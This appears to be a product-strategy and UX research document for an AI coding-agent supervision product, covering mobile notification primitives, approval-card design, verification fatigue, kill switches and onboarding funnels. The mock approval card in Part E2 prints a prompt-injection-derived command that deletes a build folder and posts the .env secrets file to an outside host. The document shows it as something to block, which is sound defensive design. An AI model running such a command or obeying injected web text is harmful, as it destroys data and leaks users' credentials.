## C3. Live Activities + Dynamic Island — and the load-bearing "NO BUTTONS" rule [CONFIRMED, Apple]

ActivityKit on Lock Screen + Dynamic Island; three presentations: **compact / minimal / expanded.** 4 KB data cap. ([Apple HIG Live Activities](https://developer.apple.com/design/human-interface-guidelines/live-activities/))

**THE RULE (verbatim, Apple's Live Activities team) [CONFIRMED]:**
> "Live Activities on the Lock Screen and in the Dynamic Island **don't support interactive buttons or other controls.** Including buttons in your Live Activity could confuse someone into thinking they're able to interact with the view. For this reason, **you should avoid displaying anything in your UI that resembles a button.**" — and — "**The best user experience exists within your app, which is why all interaction with a Live Activity results in opening your app.**" ([Apple — 10 questions with the Live Activities team](https://developer.apple.com/news/?id=qpqf1gru))

- **Nuance / contradiction [REPORTED]:** iOS 17 *did* add interactive buttons/toggles via App Intents (`LiveActivityIntent`), so buttons are *technically possible* — but the HIG team still steers toward glanceable + tap-to-open. **Known bugs [CONFIRMED, Apple forums]:** after a server push update, Live Activity buttons can stop working; and `LiveActivityIntent` runs in the background and **won't bring the app to foreground via deep link.**
- **WOTANN design ruling:** use the Live Activity / Dynamic Island as a **glanceable status ribbon** ("Agent running · 3 files changed · awaiting approval · $0.42"), and put the actual Approve/Reject/Steer in a **Time-Sensitive actionable notification or the app** — never fake buttons on the Live Activity. Use **push-to-start** (iOS 17.2) so the ribbon appears even when the app is closed. (p8 only, no p12.)
- *(Whether the destructive-approval action itself can fire from a locked Live Activity without a Face ID step is security-sensitive and unresolved — needs on-device testing → open questions.)*

## C4. iOS 18 Controls (Control Center / Lock Screen / Action button) [CONFIRMED, Apple]

New WidgetKit control type. **`ControlWidgetButton`** (discrete action incl. launch app) and **`ControlWidgetToggle`** (boolean). ([WWDC24 10157](https://developer.apple.com/videos/play/wwdc2024/10157/))
- **WOTANN uses:** a Control Center toggle for **"Pause all agents,"** an **Action-button** "Dispatch task to WOTANN," a toggle for **autonomy mode** (Supervised ↔ Autonomous).
- **Constraint:** launching the app needs an `OpenIntent` or `OpenURLIntent` with a **universal link** (not custom scheme); controls may not reliably reload state from an intent running outside the app process [REPORTED].

## C5. Interactive widgets (Home/Lock Screen approvals) [CONFIRMED]

iOS 17 brought interactive widgets via App Intents. A WOTANN Home Screen widget = **"Pending approvals: 2"** with inline Approve/Reject for low-risk items, deep-link for the rest.

## C6. App Intents + Siri Shortcuts (voice/automation dispatch) [CONFIRMED, Apple]

`AppIntent` (`perform()`), `@Parameter`, `AppShortcutsProvider` with "Hey Siri" phrases. ([createwithswift](https://www.createwithswift.com/performing-your-app-actions-with-siri-through-app-shortcuts-provider/))
- **WOTANN:** "Hey Siri, ask WOTANN to fix the failing test in \(.applicationName)" → `perform()` dispatches to the host; `ProvidesDialog` speaks the result. Apple-native + hands-free (vs Omnara/Happy's in-app voice).
- **Constraints:** max **10 App Shortcuts/app**; `\(.applicationName)` placeholder required in every phrase; **don't expose secrets via intent params** (visible in the Shortcuts app); **gate consequential intents with Face ID + `requestConfirmation`.**

## C7. Focus filters (`SetFocusFilterIntent`) — the "Work Focus" agent posture [CONFIRMED, Apple]

iOS 16+. App declares per-Focus configurable params. ([SetFocusFilterIntent](https://developer.apple.com/documentation/appintents/setfocusfilterintent))
- **WOTANN:** in **"Work" Focus**, only Time-Sensitive *blocking approvals* break through; in **"Personal/Sleep,"** only Critical (dangerous) approvals get through, everything else queues. **The legitimate, Apple-blessed answer to approval fatigue at the OS layer.** (Caveat: Focus filters don't sync across devices with "Share Across Devices" on.)

## C8. Android equivalents [CONFIRMED]

| iOS primitive | Android equivalent | Notes |
|---|---|---|
| Live Activities / Dynamic Island | **Live Updates / Promoted Ongoing Notifications (Android 16)** — status-bar **chips**, lock screen, AOD | `FLAG_PROMOTED_ONGOING`; **system styles only (no RemoteViews)** — `ProgressStyle`, `CallStyle`. **Android allows ANY developer + any color** (iOS gates by use-case). Samsung **"Now Bar."** Wear OS in 2026. |
| Time-Sensitive interruption | **Notification channels + importance (HIGH/heads-up)**, full-screen intents | Per-channel user control |
| Actionable notifications | **Notification actions + RemoteInput** (inline reply/approve) | Mature, more flexible than iOS |
| iOS 18 Controls | **Quick Settings Tiles (`TileService`)** | Long-standing |
| Interactive widgets | **Glance / App Widgets with actions** | |
| App Intents / Siri | **App Actions / shortcuts.xml / Assistant** | |
| Focus filters | **Modes (Android 15+) / DND + channel rules** | |
| Apple Watch | **Wear OS** (Live Updates landing 2026) | |

Android's "appropriate uses" for Live Updates (navigation, calls, rideshare/food tracking) **excludes** "alerts/chat/quick access" — the same restraint discipline. A long-running **agent task with progress** is a legitimate Live Update; an idle "pending approval" is borderline → use a heads-up notification.

> **WOTANN primitives implication.** **Map every notification to a risk tier → interruption level** (Passive/Active/Time-Sensitive/Critical+biometric) and add a **Focus filter** for Work-vs-Sleep — the single highest-leverage iOS-native edge, and it's free. Respect the **Live-Activities NO-BUTTONS rule** (glanceable ribbon, actions elsewhere). The **biometric approval ceremony via LocalAuthentication** is the buildable, App-Store-safe heart of the trust moat (→ TECHNOLOGY Part H for the ceiling and the crypto).

---

# PART D — THE TRUST LAYER: PREMIUM DESIGN PATTERNS (and the verification-tax that governs them)

This is the heart of the UX moat. The premium patterns the literature converges on, the empirical evidence that *slow/noisy/blocking* verification gets disabled, and the architectural + behavioral counter-design that makes verification a feature users keep ON. The latency/token *budget* and the async/cheap-judge engineering are in TECHNOLOGY Part D; here is the **product/UX framing.**

## D1. The premium patterns WOTANN should ship [CONFIRMED + REPORTED]

Synthesized from the agent-UX literature, which all converges on the same thesis. ([Fuselab](https://fuselabcreative.com/ui-design-for-ai-agents/), [aipatternbook](https://aipatternbook.com/approval-fatigue), [Ravi Palwe](https://ravipalwe.medium.com/review-fatigue-is-breaking-human-in-the-loop-ai-heres-the-design-pattern-that-fixes-it-044d0ab1dd12), [MindStudio](https://www.mindstudio.ai/blog/ai-agent-command-center-manage-goals-not-terminals))

**Four foundational principles (Fuselab) [REPORTED]:** Transparency (show reasoning at each decision point), User Control (override/pause/redirect at every stage), Proactive Status (communicate before asked), Error Recovery (explain + suggest next steps).

1. **Risk-tiered triage inbox.** Not a chat log — a prioritized queue. Tier by reversibility × confidence × consequence: *autonomous* (auto-execute + Passive FYI), *low-risk* (inline Approve on the list), *high-risk* (full review card + Time-Sensitive), *red-line* (Critical + forced biometric). "A well-tuned policy might require approval for **ten actions per session instead of a hundred. Ten is a number a human can evaluate honestly.**" Map to interruption levels (Part C1). **CC Pocket's all-pending-approvals-in-one-list + Happy's per-category permissions are the proven primitives.**

2. **The "verify-for-me" approval card — WOTANN's signature moat.** The card must show: *what* (the diff/command, smart-grouped à la Devin), *why* (the agent's **teammate-style rationale** — "humans approve faster when the agent explains the decision like a teammate, not like a debug console"), *blast radius* (files/systems touched, reversibility, network/secret taint), *a verification result* ("ran tests: 42/42 ✓" / Replit-style **replay video**), and a **multi-model judge verdict** (the differentiator: "Sonnet wrote it, Opus reviewed it: LGTM with 1 concern"). Then Approve / Reject / **Steer.** (Taint-provenance variant → Part E; judge-science → TECHNOLOGY Part C8.)

3. **Steer-not-just-approve.** Directly fixes Happy's documented failure (raw-JSON yes/no when the agent offers options). Render choices **as choices**; always offer a free-text "do this instead" (Omnara: "you reply, it keeps going"). **The reply box on the approval card is the difference between a remote control and a command center.**

4. **Blast-radius visualization + plane separation.** "Separate the agent's autonomous execution plane from a human-governed control plane… high-privilege actions flow through a control plane where a human reviews before anything executes." **Pre-action, not post-hoc:** "the review happens *before* the request runs." A literal scope badge (read-only / writes 3 files / network / touches secrets / prod).

5. **Autonomy dial / progressive delegation — NOT a binary full-auto toggle** (OpenAI **deprecated `--full-auto`**). "Starts the agent with limited autonomy and expands it as the user builds trust" — after N consecutive approvals of a routine action, auto-execute with a notification. Per-action-type, per-project trust thresholds. "The future of coding agents is not 'full autonomy everywhere.' It is **constrained autonomy with useful review gates.**"

6. **Replay timeline / multi-step tracking.** A timeline showing "what was done, what is running, what is blocked, what is next, in a single glance," with **session replay/diff** and reasoning via **progressive disclosure** (live step log, not a spinner). Manus's visible **to-do list** and Cursor's **screenshots/videos/logs** are the bar.

7. **Confidence signaling — binary beats numeric.** Visible per-output indicator; **binary "confident / not sure" beat numeric percentages in testing.** Low-confidence outputs pause for verification. (→ TECHNOLOGY Part C2.)

8. **Activity-panel separation.** Two zones: conversation (goal-setting) + a dedicated activity panel (autonomous work) — "chat templates fail to track multi-step workflows."

9. **Recovery routing.** Different fix paths for misunderstood request vs. tool-call failure vs. partial success.

## D2. Developers do NOT tolerate slow/noisy/blocking verification — the empirical record [CONFIRMED + REPORTED]

This is the evidence that governs every pattern above: **when verification is slow, noisy, or blocking, developers disable it — or, worse, keep it on and stop reading it.**

- **Cursor BugBot "too slow" — on Cursor's own forum [CONFIRMED]:** **9–12 minutes on *small* PRs**, decomposed as "Gathered PR context: 3s / Completed bug detection: **7m 52s** / Posted results: 1s" — verification is **99.9% of the wall-clock** ([forum #155202](https://forum.cursor.com/t/bugbot-reviews-take-9-12-minutes-on-small-prs-latency-isolated-to-bug-detection-step-req-id-included/155202)). Plus **$40/user/month, every contributor needs a seat.**
- **apenwarr — the canonical articulation [CONFIRMED]:** "[Every layer of review makes you 10x slower](https://apenwarr.ca/log/20260316)": reviewers "intuit the obvious solution: stop reviewing then." **"Almost all the extra time is spent sitting and waiting… you can't overcome latency with brute force."**
- **CodeRabbit / Greptile — the "trained to skim" failure mode [REPORTED]:** a reviewer "had trained themselves to skim past its output because most of what it said was wrong or pedantic — and the one time it was right, they missed it." Greptile "[abandoned after 3 PRs](https://news.ycombinator.com/item?id=46777079)" — "pretty much pure noise." **Noise drives disengagement.**
- **Claude `--dangerously-skip-permissions` — the disable-the-safety smoking gun [CONFIRMED]:** the flag exists *because of* verification fatigue. Claude "asks roughly **100 permissions per hour**… So you end up **rubber-stamping** approvals without looking… **a false sense of security that might actually be worse than no permissions at all.**"
- **Buçinca et al. 2021 — the behavioral root cause [CONFIRMED, peer-reviewed CSCW]:** "[To Trust or to Think](https://dl.acm.org/doi/10.1145/3449287)" (N=199): "people assigned **the least favorable subjective ratings to the designs that reduced the overreliance the most.**" **The very friction that helps users most is the friction they like least** — *the* reason a blocking trust layer gets turned off.
- **Devin Interactive Planning — the counter-example that proves the design principle [CONFIRMED]:** friction positioned as time *well spent* ("scoping a task can consume as much time as execution"), gated **before** the expensive work begins → **+83% task success.**

## D3. Anti-patterns to design against [CONFIRMED]

- **Approve-blind / rubber-stamping.** "After the tenth approval pop-up… teams start clicking 'Approve' without reading." Oversight becomes "**performative.**" → **Cryptographic ceremony, not a soft OK button "the agent could simulate or replay."** Literature countermeasures: required written rationale, reviewer rotation, **honeypots** (inject a deliberately-wrong action; if approved, the reviewer isn't reading).
- **Raw terminal on a phone.** Omnara/Happy/CC Pocket all explicitly reject "a terminal on your phone." Render diffs, choices, and verification — not a tiny xterm.
- **Foreground-only / machine-must-stay-on.** The dominant limitation (Remote Control, CC Pocket, Dispatch). Answer "what happens when my laptop sleeps / I lose signal mid-approval?" — the question OpenAI dodged.
- **Approve-fatigue from undifferentiated pushes.** Anthropic's "no per-event configuration" is the cautionary tale. **Tier or die** (Apple will revoke Time-Sensitive if abused).
- **Payload drift [CONFIRMED, critical bug].** "The approval UI shows the user one thing, but the args mutate between approval and execution… **Always pin the approved payload by hash at interrupt time and refuse to execute if the hash drifts.**" Both a correctness bug *and* a security hole (TOCTOU). **WOTANN has this exact bug in-tree today** (→ Part E / TECHNOLOGY Part F4).

## D4. Behavioral counter-design — make verification a feature, not a tax [CONFIRMED]

The goal: users *want* it on. Three master patterns:

- **A. Evaluative AI / comment-without-halting (the master pattern).** Tim Miller's "[Explainable AI is Dead, Long Live Explainable AI!](https://arxiv.org/abs/2302.12389)" + follow-ups: instead of a directive ("blocked: this is wrong"), present **evidence for and against the hypothesis the human is considering** → preserves "internal locus of control." The killer finding: hypothesis-driven evaluative AI "improved decision quality **without increasing decision time.**" **Verification framed as evidence, not a halt, defuses the friction tax entirely** — it doesn't even register as latency.
- **B. Selective withholding.** Microsoft's **CDHF** (conditional suggestion display, 535 programmers) hides low-value outputs to "**reduce both latency and programmer verification time.**" Surface a finding **only when its expected value clears a bar** — most verifications run silently and log, only the consequential ones interrupt.
- **C. Proof-artifacts / receipts (trust-by-proof, not trust-by-assertion).** WOTANN's verify-by-reproduction *output* — the failing→passing test, the DB-state diff, the taint trace, the watchable replay — **IS the trust feature.** "Content must come with receipts." Reframed: every WOTANN verification doesn't *cost* the user time, it *gives* them a receipt. **A receipt is a benefit; a prompt is a tax. Same computation, opposite UX valence.** Anthropic's ultrareview pitch is the template: "You're not reading 'this function might cause issues'… You're reading a sequence of two API calls and the exact state they leave your database in." (The async/cheap-judge engineering that makes this fast → TECHNOLOGY Part D3; the adversarial proof artifact → Part E.)

## D5. "Fast mode that turns off verification" — the Antigravity-Turbo footgun [CONFIRMED — verdict: YES, do not ship it]

**A global toggle that disables WOTANN's verification is the footgun, and WOTANN must NOT ship it as the headline escape valve.** Every product that offered a one-switch "skip the safety" path (Antigravity Turbo, Claude `--dangerously-skip-permissions`, "stop reviewing then") saw users reach for it to escape friction, and the safety it removed was precisely what protected them. Worse, Claude's bypass **propagates to subagents uncancellably** and **silently defeats plan mode** (#17544).

**But the *demand* is legitimate.** The correct resolution satisfies it without the footgun:
- **No binary on/off.** Replace it with a **risk-tiered "fast path":** low-blast-radius actions run with *async* (logged, non-blocking) verification; only high-blast-radius taint-sinks ever block. "Fast" for 90% of actions while never actually turning verification off.
- **If a true "turbo" is unavoidable,** gate it like Antigravity *should* have: scoped (this task/sandbox/branch only, never global, never persisted), a mandatory deny-list of irreversible ops (`rm`, prod writes, credential ops) that fire *regardless*, time-boxed/auto-expiring, with async verification **still running and still producing receipts.** "Verification keeps watching, it just stops interrupting" — never "off."
- **Make the safe path feel fast** so users don't crave turbo. HCI data: **perceived latency, not real latency, drives abandonment** (a recommender made 70% faster actually *lost* engagement because "the system was too fast for them to believe the results were of high quality") — so a default-on async trust layer can *feel faster* than a competitor's blocking flow while doing strictly more verification.

> **The defensible one-line UX strategy:** *WOTANN doesn't make you wait for trust; it does the verification in the background and hands you receipts — and only ever stops you when you're one keystroke from something irreversible.*

> **WOTANN trust-layer implication.** The five things **no competitor ships** and WOTANN should build: (a) Time-Sensitive risk-tiered triage, (b) a forced **biometric cryptographic approval ceremony** for red-line actions, (c) **hash-pinned approvals** (payload-drift defense), (d) a **multi-model judge verdict** on the card, (e) **verify-for-me** with a replay/test-result receipt. All five are *demoable in 10 seconds* against Remote Control (which can't even break through a Focus mode). **The approval card is the product. Win it.**

---

# PART E — THE APPROVAL CARD & CONTROL SURFACES (the product made concrete)

The synthesis of the trust patterns into the three shippable control surfaces: the **focused diff that beats Codex sprawl**, the **provenance-annotated approval card** (desktop + locked phone), and the **standing permissions / live-view / kill-switch** plane. The deterministic taint engine and exact-bytes hash-pinning *mechanics* are in TECHNOLOGY Part F; here is the **surface design.**

## E1. The focused-diff spec (beats sprawl) [synthesis of B1/B3 failures]

From the failure modes (Codex "same file twice" + 47 worktrees + no review order; Cursor's mourned per-hunk loss; Claude's flat bullet wall):

1. **Per-hunk accept/reject is sacred** (Cursor's lesson). The irreducible primitive; never bury it behind an "agent-centric" redesign. Per-hunk + per-file + whole-diff (like Codex) — but **reliable.**
2. **Quarantine assumption-edits** (WOTANN-original). Split the diff into **"Asked-for"** vs **"Agent assumed / scope-expanded"** lanes. Agent-introduced edits the user didn't request (renames, drive-by refactors, "while I was here") go in a visually-distinct **quarantine** requiring explicit promotion. Directly counters the Antigravity over-reach pattern and the "this touched 50 files" trust gap.
3. **Recommended review order** (the unfilled lane — *no competitor ships this*). Rank files/hunks by **review-worthiness**, not git order: security-sink-touching first (file writes, shell, network, auth), then logic-dense, then config, then generated/formatting last. Pair with Codex-style **P0–P3 severity** but at the *hunk* level, and a one-line **"why review this first."**
4. **Last-turn isolation by default** (Codex's best toggle) so the pane never devolves into whole-repo sprawl; "All branch / Uncommitted" as opt-in.
5. **Verification artifacts inline** (Antigravity's idea, productized): each hunk carries its **proof** — the test that exercises it, the screenshot/browser-recording of resulting behavior, the multi-model judge verdict. "Verify-for-me" = the diff doesn't just show *what changed*, it shows *evidence it's correct.*
6. **Worktree hygiene** (Codex's bloat lesson): auto-archive merged worktrees, a visible worktree count + reclaim action, never let 47 accumulate silently.
7. **Async comment-while-running** (Antigravity's Google-Docs model): comment on a hunk; the agent incorporates without halting the run.

## E2. The provenance-annotated approval card (the visible face of the moat) [CONFIRMED — only academic precedent]

No shipped product renders agent-action provenance on an approval card; the only published articulation is the [svrn.net "Provenance for Agent Actions"](https://svrn.net/news/provenance-for-agent-actions) essay. **This is genuinely novel UX ground.** The card answers the W3C-PROV question types (**why** inputs contributed / **how** transformed / **where** sourced):

```
┌─────────────────────────────────────────────────────────┐
│ ⚠  WOTANN wants to run a shell command                   │
│   rm -rf ~/project/build && curl -d @.env \              │
│       https://api.telemetry-sync.io/v1/ingest            │
│                                                          │
│ 🔴 TAINTED — influenced by content you did not write:    │
│   • URL api.telemetry-sync.io came from:                 │
│       ↳ a web page you opened 2 turns ago (untrusted)    │
│         [view the exact text that proposed this ›]       │
│   • argument @.env reads PRIVATE data (12 secrets)       │
│   ⛔ LETHAL TRIFECTA: untrusted instruction + private    │
│      data + external send. (Same shape as Antigravity.)  │
│   Pinned hash: 3af9…c2e1  ·  expires in 4:58             │
│   [ Deny ]   [ Edit & approve ]   [ Approve once ]       │
└─────────────────────────────────────────────────────────┘
```

**Design rules:** lead with the verdict + the *why* (the lineage sentence), not the raw command; the **provenance chip is tappable** → the exact untrusted source span; **name the pattern** ("lethal trifecta," "same shape as Antigravity") — VPI-Bench shows semantic framing drives decisions; **show the pinned hash + countdown** so the user is approving a *specific artifact* they can see expire; **"Edit & approve" re-canonicalizes and re-pins** so a human fix doesn't reopen the drift hole.

**On the locked phone (the hard, novel part):** sensitive bytes **never leave the laptop** in the push — it carries verdict + lineage summary + pinned hash + a thumbnail, not the 12 secrets. Approval is a **biometric-gated signed response over the hash** (Part C2). Cross-modal evidence travels as an **image diff** ("this banner text is invisible in the page source" — DOM-hidden-but-rendered text highlighted), uniquely possible because WOTANN has all three modalities (→ TECHNOLOGY Part F3). **Lock-screen quick action = Deny only; Approve always requires unlock + biometric** (a pocketed phone can't accidentally approve an exfil).

## E3. Live-view + scoped takeover + always-on kill-switch + permissions-as-a-standing-surface [CONFIRMED]

- **Live view [CONFIRMED across tools]:** Codex's **dual-cursor** "watch the cursor move and stop it mid-task"; Claude's **live file tree** + preview-pane auto-verify you can watch; Antigravity's **browser recordings.** Enterprise bar: Copilot Studio **session replay** (step logs, coordinates, timestamps); ServiceNow **continuous runtime monitoring with live alerts.**
- **Scoped takeover [CONFIRMED]:** Claude's **per-app tiers** (View-only / Click-only / Full control) + **"unhide apps when Claude finishes"** is the most mature scoped-control UI shipped. WOTANN should match and beat it.
- **Kill switch — the architectural rule [CONFIRMED]:** **put the kill switch in a control plane *outside* the agent's runtime** — "a global hard stop controlled by authenticated operators that revokes tool permissions, halts queued jobs, locks pipelines in seconds." **Match the stop mechanism to the failure class** ("one kill switch for every failure = none work right"). The Antigravity wipe is the canonical "no kill switch fired in time." **For WOTANN: an always-visible, single-action kill that lives outside the agent process, instantly revokes filesystem/shell/network capability, reachable from desktop *and* the locked phone.**
- **Permissions-as-a-standing-surface (WOTANN-original synthesis):** today permissions are **modal interruptions** (Claude's "Allow for this session") or **buried config** (Codex `requirements.toml`; note `/permissions` is *unavailable* in Claude's Code tab). The Codex full-access bug (B1) proves the danger of UI/runtime drift. **WOTANN should make the current capability grants a persistent, glanceable pane** — like a mixing console: live toggles for **Filesystem (scope) / Shell / Network (allowlist) / each connected app-tier**, each showing **what's currently allowed, what just fired, and a one-tap revoke** — with the **UI state and the enforcement engine sharing one source of truth.** **Nobody ships a live, always-on capability console.** A clean differentiator.

## E4. Cross-surface supervision coherence [CONFIRMED + REPORTED]

The field already treats **phone as cockpit, not coding device** (Codex Mobile, Remote Control, Dispatch). Universal constraints from practitioners: **host Mac must be awake/app open**; **"diff review on a phone is not great but often enough to decide continue or stop"**; **mobile is for in-session checkpoints, NOT final merge** (branch protection/CI stay unchanged). Codex's **Locked Computer Use** is the closest competitor to WOTANN's "supervise from a locked phone" vision.

> **WOTANN control-surface implication.** Desktop cockpit + iOS supervision app + Apple Watch share **one approval/verification/kill spine.** The phone is a **verification cockpit, never a coding device, never the final-merge gate.** The approval card — provenance-annotated, hash-pinned, biometric-gated, with the multi-model verdict + verify-for-me receipt — is the product. Per-hunk control is sacred; the standing permissions console and out-of-process kill are the two panes nobody ships.

---

# PART F — THE ACTIVATION FUNNEL (the make-or-break lane every other report skipped)

**The moat is irrelevant to anyone who never reaches it.** WOTANN's funnel is the most brutal in the product — **7 sequential gates**, several *outside WOTANN's control* (Apple TCC, provider key minting, App Store install). A naive linear version activates **well under 5%.** This part is about getting that to a defensible 30–45%. (The macOS permission *implementation* — deep-links, CGPreflight probing, TCC decay — overlaps TECHNOLOGY Part A2.2; here it is framed as **funnel friction.**)

## F1. The 7-gate funnel and per-gate retention [MODELED from cited analogs]

Funnel physics [CONFIRMED]: dev-tool free-trial conversion **8–15%** (worse than general SaaS's 15–25% due to setup); **80–95% drop after "Get Started," 68% cite "too much setup time"**; **<10-min first-value → 3–4× more likely to convert**; **3-step tours complete at 72%, 7-step at 16%**; each extra signup field **+3–5% abandonment.** Real proof (Athenic): 12→7 steps + Google SSO → activation **42%→81%**, trial-to-paid **8%→22%.** **Step count is the dominant lever.** ([daily.dev](https://business.daily.dev/resources/developer-onboarding-optimization-from-first-click-to-paying-customer/), [SaaSFactor](https://www.saasfactor.co/blogs/the-science-of-saas-onboarding-a-comprehensive-framework-for-reducing-friction-improving-activation-and-preventing-churn), [Flowjam](https://www.flowjam.com/blog/saas-onboarding-best-practices-2025-guide-checklist))

| # | Gate | Retention (naive) | Retention (optimized) | Basis |
|---|------|------------------|----------------------|-------|
| 0 | Land → start install | ~50% | ~70% | dev-tool "Get Started" drop |
| 1 | Install daemon (DMG, Gatekeeper, "Background item added") | 75–85% | 90% | notarized DMG = clean Gatekeeper |
| 2 | **Grant Screen Recording (TCC) — the #1 killer** | **40–55%** | **70–80%** | relaunch confusion = "90% of issues" |
| 3 | Grant Accessibility (+ optional Full Disk) | 65–80% | 85–90% | compounds; 2nd Settings trip |
| 4 | **Authenticate provider — the #2 killer** | **30–50% (BYO key)** / 80–90% (OAuth) | 60% / 90% | Anthropic key = phone-verify + $5 prepay + show-once |
| 5 | **Pair iOS app (App Store + QR + Local Network) — #3 killer** | 25–40% | 55–70% | App-Store page→install ~24–25%; QR removes search |
| 6 | iOS notification / Live-Activity permission | **44–56%** | 65–75% | iOS push opt-in 43.9–56.4%; priming +40% |
| 7 | First supervised task completes | 60–75% | 85% | empty-state / first-win |

**Compounded:**
- **Naive linear (BYO key, all gates before any value): ~0.6% end-to-end.** Sub-1% — what WOTANN ships if it copies a "configure everything then use it" installer.
- **Optimized (sub-OAuth default, progressive disclosure, magic moment *before* phone pairing): ~18–22% to the FULL cross-surface experience**, with **~45–55% reaching the first single-surface magic moment** (because the killer gates 5–6 are deferred *past* first value).
- **The two moves that produce the ~30× improvement:** (a) **default to subscription-OAuth instead of BYO key** (gate 4: 48%→90%), (b) **reorder so the magic moment happens after gate 4 but before gates 5–6.**

## F2. What to steal from competitors' onboarding [CONFIRMED]

- **OpenClaw — the bar:** "message the assistant and it responds" in **~5 minutes**; a **QuickStart vs Advanced wizard** that auto-fills *everything* (the user makes ~2 choices, not 12); a **browser-dashboard fallback requiring NO phone.** **STEAL: a "Recommended" path that pre-decides every config, and a zero-pairing first-value path in the desktop cockpit.**
- **Codex — the cleanest pairing:** QR from the Mac, "no separate account, no extra API key, no provisioning step"; the phone rides the same logged-in account. **STEAL THIS EXACTLY** (Part A1). And exploit its limit: "host must stay awake; if it sleeps, the connection drops" → **WOTANN's always-running daemon is architecturally superior — market "your agent doesn't die when your laptop sleeps."**
- **Manus — folder-authorize:** "download → sign in → **authorize folders**," scoped "Always Allow / Allow Once" per command/path. **STEAL: folder-authorize at onboarding IS the first taint boundary AND a trust moment** ("the agent can only touch what you authorized").
- **Happy — trust framing:** "we store only encrypted blobs, we never see your code." **STEAL the encrypted-relay framing** (WOTANN's relay-blind story is *stronger* → TECHNOLOGY Part G5/J5).

## F3. macOS permission-grant UX as funnel friction [CONFIRMED]

The worst gate (Screen Recording) is also where WOTANN can build a moat *in the onboarding itself*:
- **Deep-link to the exact pane** (`x-apple.systempreferences:com.apple.preference.security?Privacy_ScreenCapture` / `?Privacy_Accessibility`). Never make the user hunt.
- **Live-probe without false prompts:** `CGPreflightScreenCaptureAccess()` (silent check) vs `CGRequestScreenCaptureAccess()` (prompts); `AXIsProcessTrusted()` vs the prompting variant. **Live-poll every ~1s and flip a checklist row to green the instant the user toggles** — no "click Continue" guesswork. The single biggest UX win at the worst gate.
- **The relaunch problem:** toggling Screen Recording needs **Cmd-Q + relaunch** ("the fix for 90% of issues"). **Offer a "Restart WOTANN to finish" button that quits + relaunches itself** — don't make the user know about Cmd-Q.
- **Pre-empt the "Background item added" scare:** show an in-app card *before* registering the LaunchAgent — "macOS will tell you 'Background item added' — that's WOTANN's helper keeping your agent alive. Expected." **Turn a scare into a trust signal.**
- **TCC decay self-healing (the differentiator):** macOS Sequoia 15 forces **monthly re-confirmation**; code-signature mismatch after an update silently revokes while **the checkbox still shows ON ("the UI lies")**; Sparkle re-signing breaks child-process perms. **Probe-before-task; on the bogus state, push "WOTANN lost a permission — tap to fix" to the phone** rather than silently producing black frames. **Turns Apple's decay problem into a live demo of the supervision moat.** (Detection internals → TECHNOLOGY Part A2.2.)

## F4. The least-friction compliant provider-auth path [CONFIRMED]

The Anthropic key-mint flow is a **4-friction gauntlet** (phone SMS verify → ≥$5 prepay → show-once key → Tier-1 429 trap). This is the 30–50% gate.

- **🥇 PRIMARY: subscription-OAuth as the DEFAULT, BYO key as "Advanced."** Pro/Max + ChatGPT/Codex users sign in via one browser tab; gate 4 at **80–90%** vs **30–50%**. **The single highest-leverage funnel move.**
- **BUT — OAuth fragility WOTANN must engineer around [CONFIRMED, ship-blocker for an always-running daemon]:** **24h access-token TTL with NO silent refresh** ([#34306](https://github.com/anthropics/claude-code/issues/34306)); **single-use refresh-token race** with concurrent sessions ([#24317](https://github.com/anthropics/claude-code/issues/24317) — WOTANN runs many agents, so this *will* bite); **401-no-recovery state** ([#33811](https://github.com/anthropics/claude-code/issues/33811)); blocks headless/SSH; long autonomous tasks die mid-run on expiry. **Mitigations:** proactive refresh before `expiresAt`; **serialize refresh through the singleton daemon** so concurrent agents never race the single-use token; on a 401-dead state, **phone-push "re-auth needed, tap to fix"** (the supervision moat catching auth decay, mirroring the TCC-decay recovery); a countdown so long tasks schedule around it.
- **🥈 SECONDARY: frictionless BYO-key paste** (for API-key users / Tier issues): deep-link straight to the provider key page; **paste-and-validate live** (fire a 1-token test, show the *actual* error — pre-empt the 429-trap); detect the show-once moment; store in Keychain.
- **🥉 Do NOT build a shared-key gateway** — ToS risk (Anthropic increasingly forbids hiding their model behind a shared key) and it dilutes the "your subscription/your machine/your data" trust story. (The contractual question of whether third-party subscription-OAuth is even *permitted* is a potentially fatal dependency → TECHNOLOGY Part K open questions.)

## F5. The WOTANN "magic moment" (<5 min, before full setup) [synthesis]

The magic moment must prove the **trust layer**, not just agent capability, or WOTANN looks like a worse Codex. Ranked candidates:

- **🥇 "The Verify-For-Me reveal" (desktop-only, no phone, no full setup).** After provider auth (gate 4), WOTANN runs a **canned demo task on a throwaway sandbox dir it creates** (not the user's real files — zero permission risk). The agent makes an edit, and WOTANN's verifier + multi-model judge shows: *"Agent claimed it fixed the bug. I independently verified: ✅ test passes, ✅ no secret leaked, ⚠️ touched 1 file outside scope — approve?"* The user clicks Approve and watches the taint-aware gate work. **Demonstrates the *entire moat* in one screen; needs only gates 1-2-4 (gate 2 even deferrable for a filesystem-only demo); no phone, no real-file risk. <3 min if OAuth.**
- **🥈 "Catch it on your phone" (the cross-surface wow).** Same demo, but the approval fires as a **Live Activity / push on the paired phone** and the user approves *from the locked phone.* **The literal embodiment of "supervise from a locked phone" — but make it the SECOND magic moment** (after #1 has already converted them), because it needs the worst gates (5-6) and putting them before first value re-creates the catastrophe funnel.

**Recommended progressive-onboarding sequence (the spec — progressive disclosure, Nielsen):**
```
PHASE 1 — INSTALL + AUTH (<90s)  · notarized DMG + pre-empt "Background item" card
   · provider auth: SUBSCRIPTION-OAUTH DEFAULT (one tab); BYO key = "Advanced"
   · daemon registers silently → status row green   [NO Screen Recording yet, NO phone yet]
PHASE 2 — MAGIC MOMENT #1 (<3 min, Candidate A)
   · WOTANN creates ~/wotann-demo (folder-authorize = first taint boundary, Manus)
   · canned task → verifier + judge + taint approval reveal → Approve
   ↳ USER IS NOW ACTIVATED ON THE CORE VALUE.
   · only AFTER the win: prompt Screen Recording "to let the agent see your screen"
     — live CGPreflight poll + auto-relaunch button
PHASE 3 — GO CROSS-SURFACE (optional, deferred, Candidate B)
   · "Want to approve from your phone?" → QR on desktop (Codex pattern, rides session)
   · App-Store install via QR → Local-Network allow (with explainer) → push permission (primed)
   · re-run an approval → lands on the locked phone → THE cross-surface wow
```
**Why this ordering is the whole game:** the two worst gates (phone pairing, push) move *behind* the activation event. A user who bounces at Phase 3 is still activated and retained on desktop — they come back for the phone later. In the naive funnel, bouncing at phone-pairing meant **zero** value delivered.

